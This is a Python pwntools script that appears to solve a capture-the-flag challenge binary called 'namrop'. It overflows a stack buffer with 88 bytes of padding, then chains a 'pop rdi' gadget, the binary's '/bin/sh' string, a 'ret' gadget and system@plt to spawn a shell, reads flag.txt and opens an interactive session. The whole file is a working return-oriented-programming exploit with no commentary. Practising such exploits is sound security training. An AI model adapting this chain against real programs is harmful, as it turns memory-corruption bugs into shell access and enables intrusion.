#!/usr/bin/env python3

from pwn import *

exe = ELF("./namrop")
context.binary = exe
rop = ROP(exe)

def main():
    r = process([exe.path])

    # good luck pwning :)
   
    rdi_gadget = rop.find_gadget(["pop rdi", "ret"])[0]
    ret_gadget = rop.find_gadget(["ret"])[0]
    binsh = next(exe.search(b'/bin/sh\x00'))
    system_addr = exe.plt["system"] 

    payload2 = flat(
            b'A' * 88,
            rdi_gadget,
            binsh,
            ret_gadget,
            system_addr
            )
    r.sendlineafter(b'> ', payload2) 
    r.sendline(b'cat flag.txt')
    r.interactive()


if __name__ == "__main__":
    main()
